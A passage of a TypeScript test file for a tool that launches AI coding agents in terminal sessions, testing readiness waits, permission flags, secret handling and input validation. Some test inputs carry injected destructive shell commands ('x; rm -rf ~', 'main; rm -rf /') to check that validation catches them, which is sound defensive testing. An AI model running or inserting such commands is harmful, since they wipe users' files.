    expect((await startNewSession(bash.dependencies, host, start({ agent: "codex" }))).launch).toBe("unavailable");
    // The Agent in front of the shell is a start.
    const started = fakes({ afterCommand: "2.1.305" });
    expect((await startNewSession(started.dependencies, host, start({}))).launch).toBe("sent");
  });

  it("checks every value before making anything", async () => {
    const { dependencies, created, commands } = fakes();
    await expect(startNewSession(dependencies, host, start({ model: "x; rm -rf ~", checkout: "worktree", directory: "/srv/a" }))).rejects.toThrow("无效的模型名称");
    expect(commands.run).not.toHaveBeenCalled();
    expect(created).toHaveLength(0);
  });

  it("keeps the session when its Agent could not be started, and says why", async () => {
    const busy = fakes({ typed: "busy" });
    expect((await startNewSession(busy.dependencies, host, start({}))).launch).toBe("busy");
    const lost = fakes({ noTerminalFor: 1_000 });
    let clock = 0;
    lost.dependencies.now = () => (clock += 1_000);
    const outcome = await startNewSession(lost.dependencies, host, start({}));
    expect(outcome).toMatchObject({ launch: "failed", launchError: expect.stringContaining("找不到新会话") });
    expect(lost.records).toHaveLength(1);
  });

  it("types anyway once a shell that draws nothing has had its time", async () => {
    const { dependencies, backend } = fakes({ screens: Array(100).fill("") });
    let clock = 0;
    dependencies.now = () => (clock += 500);
    expect((await startNewSession(dependencies, host, start({}))).launch).toBe("sent");
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
  });

  it("waits past a Powerlevel10k-style preliminary prompt until OSC 133;A signals real shell readiness", async () => {
    const { dependencies, backend } = cloudFakes({ backend: "moshi", screens: ["~ 22:29:20\n> ", "~ 22:29:20\n> ", "~ 22:29:20\n> "] });
    let clock = 0;
    dependencies.now = () => clock;
    dependencies.sleep = vi.fn(async (ms: number) => { clock += ms; });
    const states: Array<"waiting" | "ready"> = ["waiting", "waiting", "waiting", "ready"];
    const shellPromptReady = vi.fn(async () => states.shift() ?? "ready");
    Object.assign(backend, { shellPromptReady });

    const outcome = await startNewSession(dependencies, host, start(codexCloud));
    expect(outcome.launch).toBe("sent");
    expect(shellPromptReady).toHaveBeenCalledTimes(4);
    // Never polled screen capture while waiting for OSC 133;A inside the grace window.
    expect(backend.capture).not.toHaveBeenCalled();
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
  });

  it("waits for a three-second shell startup even with a stable instant prompt", async () => {
    const { dependencies, backend } = cloudFakes({ backend: "moshi" });
    const now = dependencies.now!;
    Object.assign(backend, { shellPromptReady: async () => now() < 3_000 ? "waiting" : "ready" });
    const typeCommand = backend.typeCommand.getMockImplementation()!;
    let typedAt = 0;
    backend.typeCommand.mockImplementation((...args) => { typedAt = now(); return typeCommand(...args); });
    const outcome = await startNewSession(dependencies, host, start(codexCloud));
    expect(outcome.launch).toBe("sent");
    expect(typedAt).toBeGreaterThanOrEqual(3_000);
    expect(typedAt).toBeLessThan(3_080);
    expect(backend.capture).not.toHaveBeenCalled();
  });

  it.each(["prompt", "screen", "foreground"])("aborts a busy retry if the %s changes during the sleep", async (guard) => {
    const { dependencies, backend } = cloudFakes({ backend: "moshi" });
    const sleep = dependencies.sleep!;
    let intervened = false;
    dependencies.sleep = async (ms) => {
      await sleep(ms);
      if (ms === 150) intervened = true;
    };
    if (guard === "prompt") {
      Object.assign(backend, { shellPromptReady: async () => intervened ? "waiting" : "ready" });
    }
    backend.capture.mockImplementation(async () => intervened && guard === "screen" ? "$ user input" : "$ ");
    backend.panes.mockImplementation(async () => [pane("d0123456789", "shell", intervened && guard === "foreground" ? "vim" : "zsh")]);
    backend.typeCommand.mockResolvedValueOnce("busy").mockResolvedValue("sent");
    const outcome = await startNewSession(dependencies, host, start(codexCloud));
    expect(intervened).toBe(true);
    expect(outcome.launch).toBe("busy");
    expect(backend.typeCommand).toHaveBeenCalledTimes(1);
  });

  it("retries confirmed zero-write busy responses during shell startup, and stops if user input intervenes", async () => {
    const transient = cloudFakes({ backend: "moshi" });
    const receipt = { id: "d0123456789", pid: 78, lineageId: "original", generation: 1 };
    const create = transient.dependencies.backends.createSession;
    transient.dependencies.backends.createSession = async (host, input) => ({
      ...await create(host, input), [CREATED_TERMINAL]: receipt,
    });
    let clock = 0;
    transient.dependencies.now = () => clock;
    transient.dependencies.sleep = vi.fn(async (ms: number) => { clock += ms; });
    let calls = 0;
    transient.backend.typeCommand.mockImplementation(async () => (++calls < 3 ? "busy" : "sent"));
    const outcome = await startNewSession(transient.dependencies, host, start(codexCloud));
    expect(outcome.launch).toBe("sent");
    expect(transient.backend.typeCommand).toHaveBeenCalledTimes(3);
    for (const call of transient.backend.typeCommand.mock.calls) expect(call[4]).toBe(receipt);

    // If the shell was already ready at its prompt and then lost readiness (user typed), abort retry immediately.
    const intervened = cloudFakes({ backend: "moshi" });
    const probe = vi.fn<NonNullable<SessionBackend["shellPromptReady"]>>()
      .mockResolvedValueOnce("ready")
      .mockResolvedValueOnce("waiting");
    Object.assign(intervened.backend, { shellPromptReady: probe });
    intervened.backend.typeCommand.mockResolvedValue("busy");
    const blocked = await startNewSession(intervened.dependencies, host, start(codexCloud));
    expect(blocked.launch).toBe("busy");
    expect(intervened.backend.typeCommand).toHaveBeenCalledTimes(1);
  });
});

describe("startNewSession with other catalog Agents", () => {
  it("starts Gemini with its own flags, records it on the session, and adds the saved extra arguments and environment", async () => {
    const { dependencies, backend } = fakes({ afterCommand: "node" });
    dependencies.launchDefaults = async () => ({ agents: { gemini: { extraArgs: "--sandbox", env: { GEMINI_CLI_NO_RELAUNCH: "true" }, model: "ignored-here" } } });
    const outcome = await startNewSession(dependencies, host, start({ agent: "gemini", directory: "/srv/app", model: "gemini-2.5-pro", permission: "full", prompt: "看看 CI" }));
    expect(dependencies.sessions.create).toHaveBeenCalledWith(host, expect.objectContaining({ name: "app-gemini", agentType: "gemini" }));
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", 'env GEMINI_CLI_NO_RELAUNCH="${MOSHI_AGENT_ENV_GEMINI_CLI_NO_RELAUNCH}" gemini -m gemini-2.5-pro --yolo --sandbox --prompt-interactive \'看看 CI\'');
    expect(outcome.launch).toBe("sent");
  });

  it("persists Codex identity while leaving its launch line unchanged without saved extras", async () => {
    const { dependencies, backend } = fakes();
    dependencies.launchDefaults = async () => ({ agents: { gemini: { extraArgs: "--sandbox" } } });
    await startNewSession(dependencies, host, start({ agent: "codex", permission: "auto" }));
    expect(vi.mocked(dependencies.sessions.create).mock.calls[0][1]).toHaveProperty("agentType", "codex");
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", expect.stringMatching(/^env MOSHI_LAUNCH_ID=[0-9a-f]{16} codex --sandbox workspace-write --ask-for-approval on-request -c check_for_update_on_startup=false$/u),
      { agent: "codex", args: ["--sandbox", "workspace-write", "--ask-for-approval", "on-request", "-c", "check_for_update_on_startup=false"], env: {}, launchId: expect.stringMatching(/^[0-9a-f]{16}$/u) });
  });

  it("pastes the first message into an Agent that takes it once it is up, after its screen settles", async () => {
    const { dependencies, backend } = fakes({ afterCommand: "qwen", afterScreen: "╭──────╮\n│ > Type your message │\n╰──────╯" });
    const sendText = vi.fn(async () => "sent" as const);
    Object.assign(backend, { sendText });
    const outcome = await startNewSession(dependencies, host, start({ agent: "qwen-code", prompt: "修一下 flaky 的测试" }));
    expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", "qwen");
    expect(sendText).toHaveBeenCalledWith(host, "%7", "修一下 flaky 的测试", 0);
    expect(outcome).toEqual(expect.objectContaining({ launch: "sent" }));
    expect(outcome.launchError).toBeUndefined();
  });

  it("does not answer a first-run question with the first message", async () => {
    const { dependencies, backend } = fakes({ afterCommand: "kimi", afterScreen: "Do you trust the files in this folder?\n› 1. Yes\n  2. No\nenter confirm · esc quit" });
    const sendText = vi.fn(async () => "sent" as const);
    Object.assign(backend, { sendText });
    const outcome = await startNewSession(dependencies, host, start({ agent: "kimi", prompt: "hello" }));
    expect(sendText).not.toHaveBeenCalled();
    expect(outcome).toMatchObject({ launch: "sent", launchError: expect.stringContaining("首次启动的问题") });
  });

  it("says when the host lacks the Agent, by its command name", async () => {
    const missing = fakes({ afterCommand: "zsh", afterScreen: "% kiro-cli chat --tui\nzsh: command not found: kiro-cli\n%" });
    expect(await startNewSession(missing.dependencies, host, start({ agent: "kiro" }))).toMatchObject({ launch: "unavailable", launchError: expect.stringContaining("Kiro（kiro-cli）") });
    const viaEnv = fakes({ afterCommand: "zsh", afterScreen: "$ env GOOSE_MODE=auto goose\nenv: ‘goose’: No such file or directory\n$" });
    expect((await startNewSession(viaEnv.dependencies, host, start({ agent: "goose", permission: "full" }))).launch).toBe("unavailable");
  });

  it("refuses a level the Agent has no flag for before making anything", async () => {
    const { dependencies, created } = fakes();
    await expect(startNewSession(dependencies, host, start({ agent: "opencode", permission: "full" }))).rejects.toThrow("没有这个权限模式");
    expect(created).toHaveLength(0);
  });
});

describe("parseStartSessionInput", () => {
  const worktree = { hostId: "h", agent: "claude", directory: "/srv/app", checkout: "worktree" };

  it("drops Agent options for a plain terminal and refuses what is not documented", () => {
    expect(parseStartSessionInput({ hostId: "h", agent: "shell", model: "opus", effort: "high", permission: "full", prompt: " " }))
      .toEqual({ hostId: "h", agent: "shell", checkout: "current" });
    expect(() => parseStartSessionInput({ hostId: "h", agent: "bash" })).toThrow("请选择有效的 Agent 或终端");
    expect(parseStartSessionInput({ hostId: "h", agent: "gemini", model: "gemini-2.5-pro" })).toMatchObject({ agent: "gemini", model: "gemini-2.5-pro" });
    expect(() => parseStartSessionInput({ hostId: "h", agent: "claude", directory: "work" })).toThrow("绝对路径");
    expect(() => parseStartSessionInput({ hostId: "h", agent: "claude", checkout: "worktree" })).toThrow("先选一个仓库里的目录");
    expect(() => parseStartSessionInput({ hostId: "h", agent: "claude", name: "a b" })).toThrow("会话名只能包含");
    expect(() => parseStartSessionInput({ hostId: "h", agent: "claude", permission: "root" })).toThrow("无效的权限模式");
    expect(() => parseStartSessionInput(null)).toThrow("新建会话的请求无效");
  });

  it("keeps a new worktree's start, task and branch only for a worktree, and checks them first", () => {
    expect(parseStartSessionInput({ ...worktree, baseCommit: " ABCDEF12 ", taskName: " fix login ", branchName: "feature/login", runSetup: false }))
      .toEqual({ ...worktree, baseCommit: "abcdef12", taskName: "fix login", branchName: "feature/login", runSetup: false });
    expect(parseStartSessionInput({ ...worktree, checkout: "current", baseRemote: "refs/remotes/origin/x", taskName: "t" }))
      .toEqual({ ...worktree, checkout: "current" });
    expect(() => parseStartSessionInput({ ...worktree, baseRef: "refs/heads/main", baseRemote: "refs/remotes/origin/main" })).toThrow("只能有一个起点");
    expect(() => parseStartSessionInput({ ...worktree, branchName: "has space" })).toThrow("分支名不能含空格");
    expect(() => parseStartSessionInput({ ...worktree, taskName: "x".repeat(201) })).toThrow("任务名太长");
    expect(() => parseStartSessionInput({ ...worktree, runSetup: "no" })).toThrow("runSetup 无效");
  });

  it.each([
    ["main", "refs/heads/main"],
    [" feat/login ", "refs/heads/feat/login"],
    ["refs/heads/release", "refs/heads/release"],
  ])("normalizes the local worktree base %s", (baseRef, expected) => {
    expect(parseStartSessionInput({ ...worktree, baseRef }).baseRef).toBe(expected);
  });

  it.each(["HEAD", " HEAD ", "", "   "])("uses the checkout's HEAD for %j", (baseRef) => {
    expect(parseStartSessionInput({ ...worktree, baseRef })).not.toHaveProperty("baseRef");
  });

  it.each([{ baseCommit: "abcd1234" }, { baseRemote: "refs/remotes/origin/main" }])(
    "counts explicit HEAD as a start before considering %j", (other) => {
      expect(() => parseStartSessionInput({ ...worktree, baseRef: "HEAD", ...other })).toThrow("新 worktree 只能有一个起点");
    },
  );

  it.each(["refs/remotes/origin/main", "main; rm -rf /", "bad..name"])(
    "leaves invalid local base %s for worktree validation", (baseRef) => {
      expect(parseStartSessionInput({ ...worktree, baseRef }).baseRef).toBe(baseRef);
    },
  );
});

describe("freeSessionName", () => {
  it("names a session after its directory and Agent", () => {
    expect(freeSessionName("/srv/pg bench/", "codex", new Set())).toBe("pg-bench-codex");
    expect(freeSessionName(undefined, "claude", new Set())).toBe("moshi-claude");
    expect(freeSessionName("/", "shell", new Set(["moshi-1"]))).toBe("moshi-2");
    expect(freeSessionName("/srv/中文项目", "shell", new Set())).toBe("中文项目");
  });
});

it("applies the saved command override at the actual new-session launch", async () => {
  const { dependencies, backend } = fakes({ afterCommand: "node" });
  dependencies.launchDefaults = async () => ({ agents: { gemini: { commandOverride: "/opt/gemini --debug" } } });
  await startNewSession(dependencies, host, start({ agent: "gemini" }));
  expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", "/opt/gemini --debug");
});

it("keeps saved environment values out of visible terminal commands", async () => {
  const { dependencies, backend } = fakes();
  dependencies.launchDefaults = async () => ({ agents: { claude: { env: { API_KEY: "private-api-key" } } } });
  await startNewSession(dependencies, host, start({ agent: "claude" }));
  expect(dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({ launchEnv: { API_KEY: "private-api-key" } }));
  expect(backend.typeCommand).toHaveBeenCalledWith(host, "%7", expect.not.stringContaining("private-api-key"), expect.objectContaining({ env: { API_KEY: "private-api-key", DISABLE_AUTOUPDATER: "1" } }));
});

it("applies global defaultPermission and per-agent permission defaults while respecting overrides and unsupported levels", async () => {
  // Global defaultPermission applies when neither session nor per-agent permission is set
  const globalDefault = fakes();
  globalDefault.dependencies.launchDefaults = async () => ({ defaultPermission: "auto", agents: {} });
  await startNewSession(globalDefault.dependencies, host, start({ agent: "claude" }));
  expect(globalDefault.backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.stringContaining("--permission-mode auto"),
    expect.objectContaining({ args: ["--permission-mode", "auto"] }),
  );

  // Per-agent permission overrides global defaultPermission
  const perAgent = fakes();
  perAgent.dependencies.launchDefaults = async () => ({ defaultPermission: "full", agents: { claude: { permission: "read-only" } } });
  await startNewSession(perAgent.dependencies, host, start({ agent: "claude" }));
  expect(perAgent.backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.stringContaining("--permission-mode plan"),
    expect.objectContaining({ args: ["--permission-mode", "plan"] }),
  );

  // Explicit session permission="default" overrides global defaultPermission
  const explicitDefault = fakes();
  explicitDefault.dependencies.launchDefaults = async () => ({ defaultPermission: "auto", agents: {} });
  await startNewSession(explicitDefault.dependencies, host, start({ agent: "claude", permission: "default" }));
  expect(explicitDefault.backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.not.stringContaining("--permission-mode"),
    expect.objectContaining({ args: [] }),
  );

  // Global defaultPermission unsupported by opencode falls back safely to "default" instead of throwing
  const unsupportedGlobal = fakes({ afterCommand: "opencode" });
  unsupportedGlobal.dependencies.launchDefaults = async () => ({ defaultPermission: "full", agents: {} });
  await startNewSession(unsupportedGlobal.dependencies, host, start({ agent: "opencode" }));
  expect(unsupportedGlobal.backend.typeCommand).toHaveBeenCalledWith(host, "%7", "env OPENCODE_DISABLE_AUTOUPDATE=true opencode");

  // Explicit per-agent permission="default" overrides global defaultPermission="full"
  const perAgentDefault = fakes();
  perAgentDefault.dependencies.launchDefaults = async () => ({
    defaultPermission: "full",
    agents: { claude: { permission: "default" } },
  });
  await startNewSession(perAgentDefault.dependencies, host, start({ agent: "claude" }));
  expect(perAgentDefault.backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.not.stringContaining("--dangerously-skip-permissions"),
    expect.objectContaining({ args: [] }),
  );
});

it("keeps managed OpenCode credentials and the profile directory isolated from saved defaults", async () => {
  const { dependencies, backend } = fakes({ afterCommand: "opencode" });
  const profile = "/tmp/provider-accounts/opencode/work";
  const unset = ["OPENCODE_AUTH_CONTENT", "OPENCODE_API_KEY", "OPENCODE_DB"];
  dependencies.accountEnv = async () => ({ env: { XDG_DATA_HOME: profile }, unset });
  const saved = {
    XDG_DATA_HOME: "/tmp/other", OPENCODE_AUTH_CONTENT: "other-inline", OPENCODE_API_KEY: "other-key",
    OPENCODE_DB: "/tmp/other.db", KEEP_ME: "unrelated",
  };
  dependencies.launchDefaults = async () => ({ agents: { opencode: { env: saved } } });
  await startNewSession(dependencies, host, start({ agent: "opencode" }));
  expect(dependencies.backends.createSession).toHaveBeenCalledWith(
    host, expect.objectContaining({ launchEnv: { XDG_DATA_HOME: profile, KEEP_ME: "unrelated" } }),
  );
  const [, , line] = backend.typeCommand.mock.calls[0] as unknown as [HostRecord, string, string];
  for (const name of unset) {
    expect(line).toContain(`-u ${name} `);
    expect(line).not.toContain(`MOSHI_AGENT_ENV_${name}`);
  }
  expect(line).toContain('XDG_DATA_HOME="${MOSHI_AGENT_ENV_XDG_DATA_HOME}"');

  const system = fakes({ afterCommand: "opencode" });
  system.dependencies.launchDefaults = dependencies.launchDefaults;
  await startNewSession(system.dependencies, host, start({ agent: "opencode" }));
  expect(system.dependencies.backends.createSession).toHaveBeenCalledWith(host, expect.objectContaining({ launchEnv: saved }));
});

it("unsets masked Claude env vars in launched command unless explicitly overridden in per-agent saved env", async () => {
  const masked = fakes();
  masked.dependencies.accountEnv = vi.fn(async () => ({
    env: { CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/work-1" },
    unset: ["CLAUDE_CODE_OAUTH_TOKEN", "CLAUDE_SECURESTORAGE_CONFIG_DIR"],
  }));
  await startNewSession(masked.dependencies, host, start({ agent: "claude" }));
  expect(masked.backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.stringMatching(/^env -u CLAUDE_CODE_OAUTH_TOKEN -u CLAUDE_SECURESTORAGE_CONFIG_DIR CLAUDE_CONFIG_DIR="\$\{MOSHI_AGENT_ENV_CLAUDE_CONFIG_DIR\}" env MOSHI_LAUNCH_ID=[0-9a-f]{16} DISABLE_AUTOUPDATER=1 claude$/u),
    expect.objectContaining({
      env: { CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/work-1", DISABLE_AUTOUPDATER: "1" },
      unset: ["CLAUDE_CODE_OAUTH_TOKEN", "CLAUDE_SECURESTORAGE_CONFIG_DIR"],
    }),
  );

  // Explicit saved.env overrides unset for that specific variable
  const overridden = fakes();
  overridden.dependencies.accountEnv = vi.fn(async () => ({
    env: { CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/work-1" },
    unset: ["CLAUDE_CODE_OAUTH_TOKEN", "CLAUDE_SECURESTORAGE_CONFIG_DIR"],
  }));
  overridden.dependencies.launchDefaults = async () => ({
    agents: { claude: { env: { CLAUDE_CODE_OAUTH_TOKEN: "explicit-token" } } },
  });
  await startNewSession(overridden.dependencies, host, start({ agent: "claude" }));
  const [, , line] = overridden.backend.typeCommand.mock.calls[0] as unknown as [HostRecord, string, string];
  expect(line).toContain("-u CLAUDE_SECURESTORAGE_CONFIG_DIR");
  expect(line).not.toContain("-u CLAUDE_CODE_OAUTH_TOKEN");
  expect(line).not.toContain("explicit-token");
});

it("merges managed provider accountEnv with per-agent saved env (per-agent env wins on conflicts)", async () => {
  const { dependencies, backend } = fakes();
  dependencies.accountEnv = vi.fn(async () => ({
    CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/work-1234",
    SHARED_VAR: "from-account",
  }));
  dependencies.launchDefaults = async () => ({
    agents: {
      claude: {
        env: {
          SHARED_VAR: "from-agent-default",
          API_KEY: "secret-key",
        },
      },
    },
  });
  await startNewSession(dependencies, host, start({ agent: "claude" }));
  const expectedEnv = {
    CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/work-1234",
    SHARED_VAR: "from-agent-default",
    API_KEY: "secret-key",
  };
  expect(dependencies.accountEnv).toHaveBeenCalledWith("claude", host);
  expect(dependencies.backends.createSession).toHaveBeenCalledWith(
    host,
    expect.objectContaining({ launchEnv: expectedEnv }),
  );
  expect(backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    expect.not.stringContaining("secret-key"),
    expect.objectContaining({ env: { ...expectedEnv, DISABLE_AUTOUPDATER: "1" } }),
  );
});

it("carries pinned managed-account env and unsets when continuing a chat in a shell terminal", async () => {
  const { dependencies, backend } = fakes();
  dependencies.shellLaunchEnv = vi.fn(async () => ({
    env: { CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/pinned-1" },
    unset: ["CLAUDE_CODE_OAUTH_TOKEN"],
  }));
  await startNewSession(dependencies, host, start({
    agent: "shell",
    prompt: "claude --resume 0f0e0d0c-1111-4222-8333-444455556666 --fork-session",
    continueChatId: "chat-pinned-1",
  }));
  expect(dependencies.shellLaunchEnv).toHaveBeenCalledTimes(1);
  expect(dependencies.backends.createSession).toHaveBeenCalledWith(
    host,
    expect.objectContaining({ launchEnv: { CLAUDE_CONFIG_DIR: "/tmp/provider-accounts/claude/pinned-1" } }),
  );
  expect(backend.typeCommand).toHaveBeenCalledWith(
    host,
    "%7",
    'env -u CLAUDE_CODE_OAUTH_TOKEN CLAUDE_CONFIG_DIR="${MOSHI_AGENT_ENV_CLAUDE_CONFIG_DIR}" claude --resume 0f0e0d0c-1111-4222-8333-444455556666 --fork-session',
  );
});


it.each([
  ["claude", "claude --resume session-id --fork-session"],
  ["codex", "codex fork thread-id"],
] as const)("keeps %s identity for a terminal fork before hooks arrive", async (agent, prompt) => {
  const { dependencies } = fakes();
  const result = await startNewSession(dependencies, host, start({
    agent: "shell", prompt, continueChatId: "chat", directory: "/srv/app",
  }));
  expect(result.session).toMatchObject({ agentType: agent, displayName: `app-${agent}` });
});

it("allocates distinct Antigravity terminals and passes the handoff prompt to agy", async () => {
  const { dependencies, backend } = fakes({ backend: "moshi", listed: ["app-antigravity"], afterCommand: "agy" });
  const result = await startNewSession(dependencies, host, start({
    agent: "antigravity", directory: "/srv/app", continueChatId: "acp-chat", prompt: "# Handoff Compaction\nPrior work",
  }));
  expect(result).toMatchObject({ launch: "sent", session: { agentType: "antigravity", displayName: "app-antigravity-2" } });
  expect(backend.typeCommand).toHaveBeenCalledWith(host, "d0123456789", expect.stringContaining("agy --prompt-interactive '# Handoff Compaction"),
    { agent: "antigravity", args: [], env: { AGY_CLI_DISABLE_AUTO_UPDATE: "true" }, launchId: expect.stringMatching(/^[0-9a-f]{16}$/u) });
});

it("rejects instead of silently falling back when a pinned continuation account env fails", async () => {
  const { dependencies } = fakes();
  dependencies.shellLaunchEnv = vi.fn(async () => { throw new Error("pinned account unavailable"); });
  await expect(startNewSession(dependencies, host, start({
    agent: "shell",
    prompt: "claude --resume 0f0e0d0c-1111-4222-8333-444455556666 --fork-session",
    continueChatId: "chat-pinned-missing",
  }))).rejects.toThrow("pinned account unavailable");
  expect(dependencies.backends.createSession).not.toHaveBeenCalled();

  const nonShell = fakes();
  nonShell.dependencies.accountEnv = vi.fn(async () => { throw new Error("account expired"); });
  await expect(startNewSession(nonShell.dependencies, host, start({
    agent: "antigravity",
    continueChatId: "chat-pinned-acp",
    prompt: "continue",
  }))).rejects.toThrow("account expired");
  expect(nonShell.dependencies.backends.createSession).not.toHaveBeenCalled();
});

it.each(["claude", "codex", "shell"] as const)("stores launch identity for %s only when it is an Agent", async (agent) => {
  const { dependencies } = fakes({ afterCommand: agent });
  const result = await startNewSession(dependencies, host, start({ agent, directory: "/srv/app" }));
  const input = vi.mocked(dependencies.sessions.create).mock.calls[0][1];
  if (agent === "shell") expect(input).not.toHaveProperty("agentType");
  else {
    expect(input.agentType).toBe(agent);
    expect(result.session.agentType).toBe(agent);
  }
});
